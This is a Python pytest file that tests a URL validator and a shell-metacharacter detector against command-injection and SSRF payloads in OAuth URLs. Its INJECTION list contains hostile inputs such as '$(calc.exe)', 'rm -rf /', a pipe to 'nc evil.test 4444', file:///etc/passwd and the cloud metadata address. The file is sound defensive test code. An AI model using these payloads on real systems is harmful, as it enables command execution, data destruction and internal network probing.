import pytest
from strands_agentcore_shield.safe_input import (
    UnsafeInputError,
    has_shell_metacharacters,
    validate_safe_url,
)

GOOD = [
    "https://idp.example.com/oauth2/authorize",
    "https://idp.example.com/oauth2/authorize?client_id=abc&scope=openid%20profile&state=x_y-z",
    "https://login.example.co.uk:8443/a/b/c?x=1#frag",
    "https://[2606:4700:4700::1111]/dns-query",
]

# Payloads in the style of CVE-2025-6514: server-supplied OAuth URLs that reach a shell or opener.
INJECTION = [
    "file:/c:/windows/system32/calc.exe",
    "file:///etc/passwd",
    "javascript:alert(1)",
    "data:text/html,<script>1</script>",
    "http://idp.example.com/authorize",  # not https
    "https://idp.example.com/$(calc.exe)",
    "https://idp.example.com/${IFS}cat",
    "https://idp.example.com/`whoami`",
    "https://idp.example.com/a;rm -rf /",
    "https://idp.example.com/a|nc evil.test 4444",
    "https://idp.example.com/a%3Bcalc",
    "https://idp.example.com/a%24%28calc%29",
    "https://idp.example.com/a%60id%60",
    "https://idp.example.com/a%7Cnc",
    "https://idp.example.com/a%0Acalc",
    "https://idp.example.com/a%00",
    "https://idp.example.com/a\nHost: evil.test",
    "https://idp.example.com/a b",
    "https://idp.example.com/'; calc; '",
    'https://idp.example.com/"&calc.exe&"',
    "https://idp.example.com/a&calc.exe",  # '&' before the query string
    "https://idp.example.com/a%ZZ",
    "https://user:pass@idp.example.com/",
    "https://idp.example.com@evil.test/",
    "https://169.254.169.254/latest/meta-data/",
    "https://10.0.0.5/",
    "https://127.0.0.1:8080/",
    "https://[::1]/",
    "https://localhost/authorize",
    "https://service.internal/authorize",
    "https://printer.local/authorize",
    "https://-bad-.example.com/",
    "https://idp.example.com:99999/",
    "https:///no-host",
    "//idp.example.com/relative",
    "",
    "https://idp.example.com/" + "a" * 3000,
]


@pytest.mark.parametrize("url", GOOD)
def test_good_urls_pass(url):
    assert validate_safe_url(url) == url


@pytest.mark.parametrize("url", INJECTION)
def test_injection_and_ssrf_payloads_are_rejected(url):
    with pytest.raises(UnsafeInputError):
        validate_safe_url(url)


def test_non_strings_are_rejected():
    for value in (None, 1, ["https://a.example.com"], b"https://a.example.com"):
        with pytest.raises(UnsafeInputError):
            validate_safe_url(value)  # type: ignore[arg-type]


@pytest.mark.parametrize("value", ["a;b", "a|b", "a`b`", "$(id)", "${x}", "a\nb", "a\x00b", "a<b", 'a"b', "a'b", "a\\b", "(x)"])
def test_shell_metacharacters_are_detected(value):
    assert has_shell_metacharacters(value)


@pytest.mark.parametrize("value", ["plain text", "a-b_c.d", "Refund for order 42, approved", "x & y", "100%"])
def test_plain_text_is_not_flagged(value):
    assert not has_shell_metacharacters(value)
